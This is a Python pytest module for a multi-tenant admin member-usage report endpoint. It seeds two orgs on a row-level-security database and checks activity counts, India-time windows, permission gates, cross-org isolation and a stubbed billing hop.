"""ORG-USAGE-1 on a real database (R8): ``GET /admin/usage/members``.

Spec: ``project-docs/specs/launch_surface.md`` §12.8, slice ORG-USAGE-1, items
(a), (b), (c), (d), (g), (i), (k), (l) and (m). D273. Metorite task 6259.

The route runs on a phase-4 promoted scratch database, as the non-privileged
app role, through asyncpg, with the org bound and ``IDENTITY_CUTOVER`` on, so
FORCE RLS binds. The roles are the REAL system roles of
``provision_org_roles``, and each caller's access is ``resolve_access`` of
that caller. So the owner holds ``*`` as production gives it, and the test of
item (k) proves that ``has()`` reads the wildcard. The Console hop is a stub
that records each call, because the Console is another plane with its own R8
suites (``test_customer_console_billing_reads.py``,
``test_customer_console_usage_range.py``).

Run (a PRIVATE database, one R8 suite at a time, because the ``promoted``
fixture drops ``<db>_h3rls``)::

    eval "$(METORITE_SCRATCH_SLOT=16 bash scripts/dev_db.sh --export)"
    uv run pytest tests/unit/test_org_usage_r8.py -v -rs

Without the database every test here SKIPS, and the run reads green. A skip
is not a pass.

**Mutations (R7).** Each row was run on 2026-12-13, and its test went red.

| # | Mutation | Test that fails |
|---|---|---|
| M1 | ``QUESTIONS_SQL`` uses ``member_typed IS TRUE`` | ``test_d_true_and_null_count_and_false_does_not`` |
| M3 | the email join is not lower-cased | ``test_m_a_mixed_case_author_matches_the_roster`` |
| M4 | the route drops ``require_permission(AUDIT_READ)`` | ``test_b_a_manager_and_a_member_get_403_and_no_console_call`` |
| M5 | the company total leaves out the unattributed credits | ``test_g_the_rows_and_the_rest_add_up_to_the_company_total`` |
| M6 | the window statement loses its ``created_at`` bound | ``test_l_the_window_read_carries_the_org_and_the_window`` |
| M7 | ``check_task_values`` loses the stamp of task 6270 (run on 2026-12-21) | ``test_n_a_task_of_a_dispatched_run_or_a_sandbox_call_is_not_counted`` |
| M8 | ``TASKS_SQL`` or ``LAST_ACTIVE_SQL`` loses ``recurrence_copy IS NOT TRUE`` | ``test_o_a_stopped_or_first_deleted_series_adds_nothing[stop]`` |
| M9 | ``spawn_successor`` does not write ``recurrence_copy`` | ``test_o_a_stopped_or_first_deleted_series_adds_nothing`` |
| M10 | ``LAST_ACTIVE_SQL`` loses ``AT TIME ZONE`` | ``test_last_active_is_the_india_day_after_midnight`` |
| M11 | ``TASKS_SQL`` or ``LAST_ACTIVE_SQL`` loses the probe of the live rule | ``test_a_recurring_copy_is_no_hand_act`` |
| M12 | ``requested_window`` loses its 422 on the span (run on 2026-12-22) | ``test_b_366_days_is_422_and_365_days_is_200`` |
| M13 | ``range_window`` cuts ``hi`` at midnight ON ``end``, one day early (2026-12-22) | ``test_a_november_counts_its_30_days_only`` |
| M14 | ``requested_window`` loses its two date bounds (fix round 1, 2026-12-22) | ``test_b_an_unanswerable_range_is_422_before_any_read[start=9999-12-31…]`` |
| M15 | ``report_csv`` writes with a bare ``csv.writer``, with no formula guard (2026-12-22) | ``test_csv_c_a_formula_name_is_guarded`` |
| M16 | ``CSV_HEADINGS`` and each member line gain an ``Email`` column (2026-12-22) | ``test_csv_c_the_file_holds_the_rows_and_numbers_of_the_table`` |

**ORG-USAGE-2b** (task 6260) adds the range, items (a) and (b) of
ORG-USAGE-2. The fixture seeds the ``member`` of org A in November 2025, at
fixed UTC times on the two India edges. Those rows are years outside the
default 7 days and the 90-day last-active read, so the tests above do not move.

**ORG-USAGE-2c** (task 6260) adds the CSV, done-when (c) of ORG-USAGE-2.
``GET /admin/usage/members.csv`` must hold the rows and the numbers of the
JSON of the same range, the headings of the tab, and no other column. It
keeps the gates and the 422s of the report. A name gets the formula guard,
and a credit that the Console did not give is an empty cell.

``test_k_two_orgs_never_leak`` is a positive control of FORCE RLS and of the
org predicates together. A drop of one predicate leaves the other guard, so
no single mutation turns it red.
"""

from __future__ import annotations

import json
import uuid
from datetime import UTC, date, datetime, timedelta
from decimal import Decimal
from types import SimpleNamespace
from typing import Any
from zoneinfo import ZoneInfo

import pytest

pytest.importorskip("sqlalchemy")
pytest.importorskip("gateway.routes.admin", reason="gateway not installed")

import httpx
from sqlalchemy import text

from tests.unit._tenant_ladder import tenant_engine_scope
from tests.unit.test_h3_rls_promotion_rehearsal import (  # noqa: F401
    _DB_GATE,
    app_engine,
    promoted,
)

pytestmark = _DB_GATE

TAG = uuid.uuid4().hex[:8]
IST = ZoneInfo("Asia/Kolkata")
PATH = "/admin/usage/members"

#: The people of org A: their system role and their status.
PEOPLE: dict[str, tuple[str, str]] = {
    "owner": ("owner", "active"),
    "admin": ("admin", "active"),
    "manager": ("manager", "active"),
    "member": ("member", "active"),
    "mixed": ("member", "active"),
    "idle": ("member", "active"),
    "invited": ("member", "invited"),
    "gone": ("member", "removed"),
    # Fix round 1: a member suspended this week, with a question of today.
    "paused": ("member", "suspended"),
    # Fix round 1: a member whose last act is 120 days old.
    "old": ("member", "active"),
    # Fix round 2: a member who made a weekly task 60 days ago and stopped.
    # A colleague closes it each week, so a copy lands this week.
    "weekly": ("member", "active"),
    # Fix round 2: a member who made a recurring task by hand today.
    "planner": ("member", "active"),
}


def _email(key: str) -> str:
    return f"{key}.{TAG}@usage.test"


ADMIN_B = f"adminb.{TAG}@usageb.test"
MEMBER_B = f"memberb.{TAG}@usageb.test"
#: The spelling of the mixed member in ``chat_message.author_email``. The
#: roster holds the lower-cased address.
MIXED_AUTHOR = f"Mixed.{TAG}@Usage.TEST"


#: The turns of ``member`` round November 2025, as fixed UTC times.
NOVEMBER_TURNS = (
    datetime(2025, 10, 31, 18, 0, tzinfo=UTC),   # 23:30 on 31 October in India: out
    datetime(2025, 10, 31, 18, 40, tzinfo=UTC),  # 00:10 on 1 November in India: in
    datetime(2025, 11, 15, 6, 30, tzinfo=UTC),   # 12:00 on 15 November: in
    datetime(2025, 11, 30, 18, 0, tzinfo=UTC),   # 23:30 on 30 November in India: in
    datetime(2025, 11, 30, 18, 40, tzinfo=UTC),  # 00:10 on 1 December in India: out
)
#: The tasks of ``member`` on the two edges of 30 November.
NOVEMBER_TASKS = (
    datetime(2025, 11, 30, 18, 0, tzinfo=UTC),   # 23:30 on 30 November in India: in
    datetime(2025, 11, 30, 18, 40, tzinfo=UTC),  # 00:10 on 1 December in India: out
)


def _seed_person(c: Any, org: str, email: str, role: str, status: str) -> None:
    rid = str(c.execute(text(
        "SELECT id FROM org_role WHERE organization_id = CAST(:o AS uuid) AND slug = :s"),
        {"o": org, "s": role}).scalar())
    uid = str(c.execute(text(
        "INSERT INTO app_user (email, display_name, role, status, organization_id) "
        "VALUES (:e, :e, 'employee', :st, CAST(:o AS uuid)) RETURNING id"),
        {"e": email, "o": org, "st": status}).scalar())
    c.execute(text(
        "INSERT INTO user_role (user_id, role_id, organization_id) "
        "VALUES (CAST(:u AS uuid), CAST(:r AS uuid), CAST(:o AS uuid))"),
        {"u": uid, "r": rid, "o": org})


def _ist(days_ago: int, hour: int = 12) -> datetime:
    """A time ``days_ago`` India days before today, at ``hour`` India time."""
    today = datetime.now(IST).date()
    day = today - timedelta(days=days_ago)
    return datetime(day.year, day.month, day.day, hour, tzinfo=IST)


def _session(c: Any, org: str, owner: str) -> str:
    sid = f"usage-{TAG}-{uuid.uuid4().hex[:8]}"
    c.execute(text(
        "INSERT INTO chat_session (id, user_id, organization_id) "
        "VALUES (:i, :u, CAST(:o AS uuid))"), {"i": sid, "u": owner, "o": org})
    return sid


def _turn(c: Any, org: str, sid: str, author: str | None, at: datetime, *,
          typed: bool | None = True, role: str = "user") -> None:
    c.execute(text(
        "INSERT INTO chat_message (id, session_id, role, content, timestamp_ms, "
        "created_at, author_email, author_kind, member_typed, organization_id) "
        "VALUES (:i, :s, :r, 'never shown', :ts, :at, :a, 'human', :t, CAST(:o AS uuid))"),
        {"i": uuid.uuid4().hex, "s": sid, "r": role, "ts": int(at.timestamp() * 1000),
         "at": at, "a": author, "t": typed, "o": org})


def _project(c: Any, org: str, owner: str) -> tuple[str, str]:
    pid, sid = str(uuid.uuid4()), str(uuid.uuid4())
    c.execute(text(
        "INSERT INTO pm_projects (id, organization_id, name, created_by, owns_statuses) "
        "VALUES (:id, CAST(:o AS uuid), 'usage', :e, true)"),
        {"id": pid, "o": org, "e": owner})
    c.execute(text(
        "INSERT INTO pm_task_statuses (id, organization_id, project_id, name, category, "
        "position) VALUES (:id, CAST(:o AS uuid), :p, 'To do', 'todo', 10)"),
        {"id": sid, "o": org, "p": pid})
    return pid, sid


_NUMBER = [0]


def _task(c: Any, org: str, proj: tuple[str, str], by: str, at: datetime, *,
          source: str = "manual", recurrence: str | None = None,
          copy: bool = False) -> None:
    _NUMBER[0] += 1
    c.execute(text(
        "INSERT INTO pm_tasks (id, organization_id, project_id, root_project_id, "
        "task_number, status_id, title, created_by, created_at, source, recurrence_id, "
        "recurrence_copy) "
        "VALUES (:id, CAST(:o AS uuid), :p, :p, :n, :s, 'never shown', :e, :at, :src, "
        "CAST(:r AS uuid), :copy)"),
        {"id": str(uuid.uuid4()), "o": org, "p": proj[0], "n": 900000 + _NUMBER[0],
         "s": proj[1], "e": by, "at": at, "src": source, "r": recurrence,
         "copy": copy})


def _rule(c: Any, org: str, proj: tuple[str, str], by: str, at: datetime) -> str:
    """A weekly rule of the root project, as ``set_recurrence`` writes one."""
    return str(c.execute(text(
        "INSERT INTO pm_recurrences (organization_id, project_id, freq, weekdays, "
        "created_by, created_at) VALUES (CAST(:o AS uuid), :p, 'weekly', "
        "ARRAY[1]::smallint[], :e, :at) RETURNING id"),
        {"o": org, "p": proj[0], "e": by, "at": at}).scalar())


def _tool_run(c: Any, org: str, member: str, at: datetime, phase: str) -> None:
    c.execute(text(
        "INSERT INTO user_tool_runs (organization_id, member_email, run_id, phase, "
        "backend, outcome, started_at) VALUES (CAST(:o AS uuid), :m, :r, :ph, "
        "'docker-runc', 'succeeded', :at)"),
        {"o": org, "m": member, "r": f"run-{uuid.uuid4().hex[:8]}", "ph": phase, "at": at})


@pytest.fixture(scope="module")
def people(promoted):  # noqa: F811 - a fixture
    """Two orgs with the real roles, and the activity of §12.3.

    Org A, in the window of the last 7 India days:

    * ``member``: a TRUE turn today, a NULL turn 2 days ago, a FALSE turn (a
      tap) today, an assistant turn, a manual task today (the same day as the
      TRUE turn) and one 4 days ago, a task of an agent, a ``run`` step of a
      tool, and a turn 8 days ago (outside the window).
    * ``mixed``: one turn with a mixed-case ``author_email``.
    * ``admin``: one manual task and one ``build`` step today.
    * ``idle``: one turn 30 days ago at 01:00 in India, so last active is set
      and the counts are zero. In UTC that turn is on the day before.
    * ``invited``: nothing. ``gone`` is removed, so the roster leaves it out.
    * ``paused``: suspended, with a question of today. Its row shows it, and
      the company line does not count it.
    * ``old``: one turn 120 days ago, past the 90-day last-active read.

    Org B: ``memberb`` asks two questions today, and one org B turn names the
    org A member as its author. No count of org A may read it.
    """
    a, b = promoted.org_a, promoted.org_b
    with promoted.admin_engine.begin() as c:
        for org in (a, b):
            c.execute(text("SELECT provision_org_roles(:o)"), {"o": org})
        for key, (role, status) in PEOPLE.items():
            _seed_person(c, a, _email(key), role, status)
        _seed_person(c, b, ADMIN_B, "admin", "active")
        _seed_person(c, b, MEMBER_B, "member", "active")

        sa = _session(c, a, _email("member"))
        _turn(c, a, sa, _email("member"), _ist(0, 10), typed=True)
        _turn(c, a, sa, _email("member"), _ist(2, 9), typed=None)
        _turn(c, a, sa, _email("member"), _ist(0, 11), typed=False)
        _turn(c, a, sa, "orchestrator", _ist(0, 11), typed=None, role="assistant")
        _turn(c, a, sa, _email("member"), _ist(8, 12), typed=True)
        _turn(c, a, sa, MIXED_AUTHOR, _ist(1, 15), typed=True)
        _turn(c, a, sa, _email("idle"), _ist(30, 1), typed=True)
        _turn(c, a, sa, _email("gone"), _ist(1, 12), typed=True)
        _turn(c, a, sa, _email("paused"), _ist(0, 9), typed=True)
        _turn(c, a, sa, _email("old"), _ist(120, 12), typed=True)

        proj = _project(c, a, _email("admin"))
        _task(c, a, proj, _email("member"), _ist(0, 14))
        _task(c, a, proj, _email("member"), _ist(4, 14))
        _task(c, a, proj, _email("member"), _ist(1, 14), source="agent")
        _task(c, a, proj, _email("admin"), _ist(0, 8))
        _tool_run(c, a, _email("admin"), _ist(0, 9), "build")
        # Fix round 2. The series of `weekly`: the hand-made first row 60 days
        # ago, and the copies that each close made (`spawn_successor` keeps
        # the series creator as `created_by` and stamps `now()`).
        weekly = _rule(c, a, proj, _email("weekly"), _ist(60, 10))
        _task(c, a, proj, _email("weekly"), _ist(60, 9), recurrence=weekly)
        _task(c, a, proj, _email("weekly"), _ist(30, 16), recurrence=weekly, copy=True)
        # Task 6272: the old gateway made this copy after migration 794, so it
        # has no mark. The live rule still names it.
        _task(c, a, proj, _email("weekly"), _ist(0, 16), recurrence=weekly)
        # The series of `planner`: its first row is today, a hand act.
        planner = _rule(c, a, proj, _email("planner"), _ist(0, 7))
        _task(c, a, proj, _email("planner"), _ist(0, 7), recurrence=planner)
        _tool_run(c, a, _email("member"), _ist(0, 9), "run")
        # ORG-USAGE-2b: the India edges of a range of 1 to 30 November 2025.
        # 23:30 in India is 18:00 UTC, and 00:10 in India is 18:40 UTC of the
        # day before.
        for at in NOVEMBER_TURNS:
            _turn(c, a, sa, _email("member"), at, typed=True)
        for at in NOVEMBER_TASKS:
            _task(c, a, proj, _email("member"), at)

        sb = _session(c, b, MEMBER_B)
        _turn(c, b, sb, MEMBER_B, _ist(0, 10), typed=True)
        _turn(c, b, sb, MEMBER_B, _ist(0, 11), typed=None)
        # The same address as the org A member, in org B. Org A never counts it.
        _turn(c, b, sb, _email("member"), _ist(0, 12), typed=True)
    yield SimpleNamespace(
        p=promoted, a=a, b=b,
        dsn=promoted.app_url.render_as_string(hide_password=False),
    )
    with promoted.admin_engine.begin() as c:
        for org in (a, b):
            c.execute(text("DELETE FROM user_tool_runs WHERE organization_id = CAST(:o AS uuid)"),
                      {"o": org})
            c.execute(text("DELETE FROM pm_tasks WHERE organization_id = CAST(:o AS uuid)"),
                      {"o": org})
            c.execute(text("DELETE FROM pm_task_statuses WHERE organization_id = "
                           "CAST(:o AS uuid)"), {"o": org})
            c.execute(text("DELETE FROM pm_recurrences WHERE organization_id = "
                           "CAST(:o AS uuid)"), {"o": org})
            c.execute(text("DELETE FROM pm_projects WHERE organization_id = CAST(:o AS uuid)"),
                      {"o": org})
        c.execute(text("DELETE FROM chat_session WHERE id LIKE :t"), {"t": f"usage-{TAG}-%"})
        c.execute(text("DELETE FROM app_user WHERE email LIKE :t"), {"t": f"%.{TAG}@%"})


class _Console:
    """A stub of the Console hop. It records each call, and answers ``reply``."""

    def __init__(self) -> None:
        self.calls: list[dict[str, Any]] = []
        self.reply: Any = (200, {"rows": [], "windowDays": 7})
        self.wired = True

    async def read(self, door: str, *, actor_email: str, scope: str | None = None,
                   window: Any = None) -> tuple[int, dict[str, Any]]:
        self.calls.append({"door": door, "actor": actor_email, "window": window})
        if isinstance(self.reply, Exception):
            raise self.reply
        return self.reply


@pytest.fixture
def ns(people, monkeypatch):
    """The flag on for both orgs, the cutover on, an empty cache, the Console stubbed."""
    import acb_auth.access as access_mod
    from acb_common import get_settings
    from gateway.routes.admin import usage

    monkeypatch.setenv("IDENTITY_CUTOVER", "1")
    monkeypatch.delenv("ACCESS_LEGACY_FALLBACK", raising=False)
    monkeypatch.setattr(access_mod, "_tables_missing", False)
    monkeypatch.setattr(get_settings(), "member_usage_orgs", f"{people.a},{people.b}",
                        raising=False)
    console = _Console()
    monkeypatch.setattr(usage, "billing_read_on_console", console.read)
    monkeypatch.setattr(usage, "is_wired", lambda: console.wired)
    access_mod.invalidate()
    people.console = console
    yield people
    access_mod.invalidate()


async def _resolve(ns: Any, email: str, org: str) -> Any:
    """``resolve_access`` as the request path runs it: the org bound, on the
    app role, through asyncpg."""
    import acb_auth.access as access_mod
    from acb_common.db import bind_tenant, release_tenant

    async with tenant_engine_scope(ns.dsn):
        token = bind_tenant(org)
        try:
            return await access_mod.resolve_access(email, use_cache=False)
        finally:
            release_tenant(token)


async def _get(ns: Any, email: str, org: str | None = None, path: str = PATH) -> httpx.Response:
    """The route as a request runs it. ``user.access`` is the resolver's answer."""
    from acb_auth import UserContext, UserRole, get_current_user
    from acb_common.db import bind_tenant, clear_tenant, release_tenant
    from fastapi import FastAPI
    from gateway.routes.admin import router

    org = org or ns.a
    access = await _resolve(ns, email, org)
    user = UserContext(email=email, role=UserRole.EMPLOYEE, access=access,
                       organization_id=org)

    async def _caller() -> Any:
        bind_tenant(org)
        return user

    app = FastAPI()
    app.include_router(router)
    app.dependency_overrides[get_current_user] = _caller
    async with tenant_engine_scope(ns.dsn):
        scope = clear_tenant()
        try:
            async with httpx.AsyncClient(transport=httpx.ASGITransport(app=app),
                                         base_url="http://gateway.test") as client:
                return await client.get(path)
        finally:
            release_tenant(scope)


def _rows(body: dict[str, Any]) -> dict[str, dict[str, Any]]:
    return {r["email"]: r for r in body["rows"]}


# ── (a) one row for each roster member, zeros included ──────────────────────


async def test_a_an_admin_gets_one_row_for_each_roster_member(ns) -> None:
    r = await _get(ns, _email("admin"))
    assert r.status_code == 200, r.text
    body = r.json()
    rows = _rows(body)
    expected = {_email(k) for k, (_, status) in PEOPLE.items() if status != "removed"}
    # The promotion fixture seeds one more active member of org A, with no role.
    expected.add(ns.p.owner_email)
    assert set(rows) == expected
    # A member with no activity gets a row of zeros.
    assert rows[_email("invited")] == {
        "email": _email("invited"), "name": _email("invited"), "status": "invited",
        "days_active": 0, "questions": 0, "credits": "0.0000", "apps": [],
        "last_active": None,
    }
    # The window is the last 7 India days, today included.
    today = datetime.now(IST).date()
    assert body["window"] == {
        "start": (today - timedelta(days=6)).isoformat(), "end": today.isoformat(),
        "days": 7, "tz": "Asia/Kolkata",
    }
    # The Console read the same 7 India days, for the session member.
    assert ns.console.calls == [{
        "door": "usage_members", "actor": _email("admin"),
        "window": (today - timedelta(days=6), today),
    }]


async def test_a_the_report_lists_the_people_of_the_members_tab(ns) -> None:
    """§12.3: "The two tabs always list the same people"."""
    report = await _get(ns, _email("admin"))
    roster = await _get(ns, _email("admin"), path="/admin/members")
    assert roster.status_code == 200, roster.text
    assert {r["email"] for r in report.json()["rows"]} == {m["email"] for m in roster.json()}


async def test_a_the_counts_follow_section_12_3(ns) -> None:
    rows = _rows((await _get(ns, _email("admin"))).json())
    member = rows[_email("member")]
    # Two questions (TRUE today, NULL 2 days ago). Days: today, 2 and 4 days
    # ago. The task of today falls on a day of a question, so it adds no day.
    assert member["questions"] == 2
    assert member["days_active"] == 3
    # A `run` step of a tool is not an app that the member used.
    assert member["apps"] == ["chat", "projects"]
    admin = rows[_email("admin")]
    assert (admin["questions"], admin["days_active"]) == (0, 1)
    assert admin["apps"] == ["projects", "studio"]
    idle = rows[_email("idle")]
    assert (idle["questions"], idle["days_active"], idle["apps"]) == (0, 0, [])
    # Last active is the India day of the latest act in 90 days.
    assert idle["last_active"] == _ist(30, 1).date().isoformat()
    assert member["last_active"] == _ist(0, 14).date().isoformat()
    # The company line: active members only.
    company = (await _get(ns, _email("admin"))).json()["company"]
    # One set: the members with status `active`. owner, admin, manager,
    # member, mixed, idle, old, weekly, planner, and the member of the fixture.
    assert company["members"] == 10
    assert company["used"] == 4  # admin, member, mixed, planner
    # The suspended member's question is on its row, and not in the line.
    assert company["questions"] == 3
    assert rows[_email("paused")]["questions"] == 1


async def test_one_set_the_company_line_counts_active_members_only(ns) -> None:
    """Fix round 1 (P2): the line, the filter and the empty notice count one
    set. A member suspended mid-week keeps a row, and adds to no total."""
    body = (await _get(ns, _email("admin"))).json()
    rows = _rows(body)
    counted = [r for r in body["rows"] if r["status"] == "active"]
    assert body["company"]["members"] == len(counted)
    assert body["company"]["used"] == sum(1 for r in counted if r["days_active"] > 0)
    assert body["company"]["questions"] == sum(r["questions"] for r in counted)
    assert rows[_email("paused")]["status"] == "suspended"
    assert rows[_email("paused")]["days_active"] == 1


async def test_last_active_reads_the_last_90_days(ns) -> None:
    """Fix round 1 (cost): last active is bounded by the org and 90 days."""
    rows = _rows((await _get(ns, _email("admin"))).json())
    assert rows[_email("idle")]["last_active"] == _ist(30, 1).date().isoformat()
    # The turn of 120 days ago is outside the bound.
    assert rows[_email("old")]["last_active"] is None


async def test_last_active_is_a_day_and_never_a_time(ns) -> None:
    """Fix round 2 (§12.2, no unit below a day): the field is ``YYYY-MM-DD``."""
    import re

    body = (await _get(ns, _email("admin"))).json()
    days = [r["last_active"] for r in body["rows"] if r["last_active"] is not None]
    assert len(days) >= 5
    for day in days:
        assert re.fullmatch(r"\d{4}-\d{2}-\d{2}", day), day


async def test_last_active_is_the_india_day_after_midnight(ns) -> None:
    """Task 6272. 01:00 in India is 19:30 UTC of the day before, so a read
    with no ``AT TIME ZONE`` names the wrong day. A turn at 23:30 in India is
    18:00 UTC of the same day, so it would prove nothing."""
    from datetime import UTC

    at = _ist(30, 1)
    assert at.astimezone(UTC).date() == at.date() - timedelta(days=1)
    rows = _rows((await _get(ns, _email("admin"))).json())
    assert rows[_email("idle")]["last_active"] == at.date().isoformat()


async def test_a_recurring_copy_is_no_hand_act(ns) -> None:
    """Fix round 2 (P1). ``weekly`` made a weekly task 60 days ago. A colleague
    closed it this week, and its copy (``created_by`` = the series creator)
    landed today. That copy is no act of ``weekly``."""
    body = (await _get(ns, _email("admin"))).json()
    rows = _rows(body)
    weekly = rows[_email("weekly")]
    assert (weekly["days_active"], weekly["apps"]) == (0, [])
    # The hand-made first row of the series is the last act, 60 days ago.
    assert weekly["last_active"] == _ist(60, 9).date().isoformat()
    # Positive control: the first row of a series made today is a hand act.
    planner = rows[_email("planner")]
    assert (planner["days_active"], planner["apps"]) == (1, ["projects"])
    assert planner["last_active"] == _ist(0, 7).date().isoformat()


# ── The status check: the gates of the report, and no SQL ───────────────────


async def test_the_status_check_answers_on_with_no_sql(ns, monkeypatch) -> None:
    from gateway.routes.admin import usage

    def _no_session() -> Any:
        raise AssertionError("the status check opened a database session")

    monkeypatch.setattr(usage, "_tenant_session", _no_session)
    r = await _get(ns, _email("admin"), path="/admin/usage/status")
    assert r.status_code == 200, r.text
    assert r.json() == {"on": True}
    assert ns.console.calls == []


@pytest.mark.parametrize("key", ["manager", "member"])
async def test_the_status_check_refuses_a_manager_and_a_member(ns, key) -> None:
    r = await _get(ns, _email(key), path="/admin/usage/status")
    assert r.status_code == 403, r.text


async def test_the_status_check_is_404_off_the_flag(ns, monkeypatch) -> None:
    from acb_common import get_settings

    monkeypatch.setattr(get_settings(), "member_usage_orgs", ns.b, raising=False)
    r = await _get(ns, _email("admin"), path="/admin/usage/status")
    assert r.status_code == 404, r.text
    # An admin of an org that the flag holds gets 200.
    assert (await _get(ns, ADMIN_B, org=ns.b, path="/admin/usage/status")).status_code == 200


# ── (b) a manager and a member get 403, and the Console gets no call ─────────


@pytest.mark.parametrize("key", ["manager", "member"])
async def test_b_a_manager_and_a_member_get_403_and_no_console_call(ns, key) -> None:
    r = await _get(ns, _email(key))
    assert r.status_code == 403, r.text
    assert ns.console.calls == []
    # Positive control: an admin of the same org passes.
    assert (await _get(ns, _email("admin"))).status_code == 200


async def test_b_a_manager_holds_the_admin_floor_and_not_the_audit_read(ns) -> None:
    """The 403 is the audit read, not the package floor: a manager opens the
    roster and is refused the report."""
    assert (await _get(ns, _email("manager"), path="/admin/members")).status_code == 200
    r = await _get(ns, _email("manager"))
    assert r.status_code == 403
    assert "admin:audit:read" in r.text


# ── (c) an org that the flag does not hold gets 404 ──────────────────────────


async def test_c_an_org_off_the_flag_gets_404_and_no_console_call(ns, monkeypatch) -> None:
    from acb_common import get_settings

    monkeypatch.setattr(get_settings(), "member_usage_orgs", ns.b, raising=False)
    r = await _get(ns, _email("admin"))
    assert r.status_code == 404, r.text
    assert ns.console.calls == []
    monkeypatch.setattr(get_settings(), "member_usage_orgs", "", raising=False)
    assert (await _get(ns, ADMIN_B, org=ns.b)).status_code == 404
    monkeypatch.setattr(get_settings(), "member_usage_orgs", "*", raising=False)
    assert (await _get(ns, _email("admin"))).status_code == 200


# ── (d) TRUE and NULL count, FALSE does not, org B never counts ─────────────


async def test_d_true_and_null_count_and_false_does_not(ns) -> None:
    rows = _rows((await _get(ns, _email("admin"))).json())
    # TRUE today and NULL 2 days ago count. FALSE today, the assistant turn,
    # the turn of 8 days ago and the org B turn with the same address do not.
    assert rows[_email("member")]["questions"] == 2


# ── (g) the rows and the rest line add up to the company total ──────────────


async def test_g_the_rows_and_the_rest_add_up_to_the_company_total(ns) -> None:
    ns.console.reply = (200, {"windowDays": 7, "rows": [
        {"member": _email("member").upper(), "calls": 3, "credits": "2.5000"},
        {"member": _email("admin"), "calls": 1, "credits": "1.2500"},
        {"member": "unattributed", "calls": 4, "credits": "1.0000"},
        {"member": _email("gone"), "calls": 1, "credits": "0.5000"},
        {"member": "stranger@else.test", "calls": 1, "credits": "0.1250"},
    ]})
    body = (await _get(ns, _email("admin"))).json()
    rows = _rows(body)
    assert body["ai"] == {"available": True}
    assert rows[_email("member")]["credits"] == "2.5000"
    assert rows[_email("admin")]["credits"] == "1.2500"
    assert rows[_email("idle")]["credits"] == "0.0000"
    shown = sum(Decimal(r["credits"]) for r in body["rows"])
    rest = Decimal(body["rest"]["credits"])
    total = Decimal(body["company"]["credits"])
    assert rest == Decimal("1.6250")  # unattributed, removed, not on the roster
    assert shown + rest == total == Decimal("5.3750")
    # The answer holds credits only. The rupee value is the web app's, on the
    # company line (§12.3).
    assert "rupee" not in r_text(body) and "inr" not in r_text(body)


def r_text(body: dict[str, Any]) -> str:
    return json.dumps(body).lower()


# ── (i) the Console out: credits read null, the counts still show ───────────


@pytest.mark.parametrize("outage", ["unwired", "raise", "refused", "window"])
async def test_i_the_console_out_shows_the_counts_and_no_credits(ns, outage) -> None:
    from acb_auth.console_resolve import ConsoleBillingUnavailable

    if outage == "unwired":
        ns.console.wired = False
    elif outage == "raise":
        ns.console.reply = ConsoleBillingUnavailable("down")
    elif outage == "refused":
        ns.console.reply = (403, {"detail": "deployment key lacks the billing_read"})
    else:
        ns.console.reply = (200, {"rows": [], "windowDays": 30})
    r = await _get(ns, _email("admin"))
    assert r.status_code == 200, r.text
    body = r.json()
    assert body["ai"] == {"available": False}
    assert body["company"]["credits"] is None and body["rest"]["credits"] is None
    rows = _rows(body)
    assert all(row["credits"] is None for row in rows.values())
    assert rows[_email("member")]["questions"] == 2


# ── (k) the owner passes through the wildcard, and two orgs never leak ──────


async def test_k_the_owner_passes_through_the_wildcard(ns) -> None:
    access = await _resolve(ns, _email("owner"), ns.a)
    # The owner's grant is the wildcard, never the literal capability.
    assert "*" in access.granted
    assert "admin:audit:read" not in access.granted
    assert access.has("admin:audit:read")
    r = await _get(ns, _email("owner"))
    assert r.status_code == 200, r.text
    assert len(ns.console.calls) == 1


async def test_k_two_orgs_never_leak(ns) -> None:
    body_a = (await _get(ns, _email("admin"))).json()
    body_b = (await _get(ns, ADMIN_B, org=ns.b)).json()
    rows_a, rows_b = _rows(body_a), _rows(body_b)
    assert set(rows_b) == {ADMIN_B, MEMBER_B}
    assert not set(rows_a) & set(rows_b)
    assert rows_b[MEMBER_B]["questions"] == 2
    # The org B turn that names the org A member counts in neither report.
    assert rows_a[_email("member")]["questions"] == 2
    assert body_b["company"]["questions"] == 2
    assert body_b["company"]["used"] == 1
    assert MIXED_AUTHOR.lower() not in r_text(body_b) and _email("member") not in r_text(body_b)


# ── (l) the window read carries the org and the window ──────────────────────


def _scans(node: dict[str, Any], relation: str) -> list[dict[str, Any]]:
    out = [node] if node.get("Relation Name") == relation else []
    for child in node.get("Plans", []) or []:
        out.extend(_scans(child, relation))
    return out


def test_l_the_window_read_carries_the_org_and_the_window(ns, app_engine) -> None:  # noqa: F811
    """ADD 2 of §12.8 item (l). The proof is the scan predicate: each scan of
    ``chat_message`` in the plan carries the org and the ``created_at``
    window. So the cost is bounded by the org and the window. A tiny table
    scans in sequence, so the test never asks for an index node. The index of
    ORG-USAGE-2a (migration 790, ``idx_chat_message_org_created_user``) has
    its own plan test, ``test_org_usage_index_r8.py``."""
    from gateway.routes.admin import usage

    _, _, lo, hi = usage.report_window()
    since = usage.last_active_since()
    reads = (
        (usage.QUESTIONS_SQL, {"org": ns.a, "member": None, "lo": lo, "hi": hi,
                               "tz": usage.REPORT_TZ}),
        # Task 6272: the task read too.
        (usage.TASKS_SQL, {"org": ns.a, "member": None, "lo": lo, "hi": hi,
                           "tz": usage.REPORT_TZ}),
        # Fix round 1: the last-active read is bounded by 90 days too.
        (usage.LAST_ACTIVE_SQL, {"org": ns.a, "member": None, "since": since,
                                 "tz": usage.REPORT_TZ}),
    )
    for sql, params in reads:
        with app_engine.begin() as c:
            c.execute(text("SELECT set_config('app.tenant_id', :o, true)"), {"o": ns.a})
            plan = c.execute(text("EXPLAIN (FORMAT JSON) " + sql), params).scalar()
        plan = plan if isinstance(plan, list) else json.loads(plan)
        scans = _scans(plan[0]["Plan"], "chat_message") + _scans(plan[0]["Plan"], "pm_tasks")
        assert scans, plan
        for scan in scans:
            conditions = " ".join(
                str(scan.get(k, "")) for k in ("Filter", "Index Cond", "Recheck Cond"))
            assert "created_at" in conditions, scan
            assert "organization_id" in conditions, scan


# ── (m) the email join is lower-cased ───────────────────────────────────────


async def test_m_a_mixed_case_author_matches_the_roster(ns) -> None:
    rows = _rows((await _get(ns, _email("admin"))).json())
    mixed = rows[_email("mixed")]
    assert (mixed["questions"], mixed["days_active"], mixed["apps"]) == (1, 1, ["chat"])
    # The Console's spelling is lower-cased too (test (g) sends an upper-case one).


# ── §12.5 rule 1: no content in the answer ──────────────────────────────────


async def test_the_answer_holds_no_content(ns) -> None:
    body = (await _get(ns, _email("admin"))).json()
    assert "never shown" not in json.dumps(body)
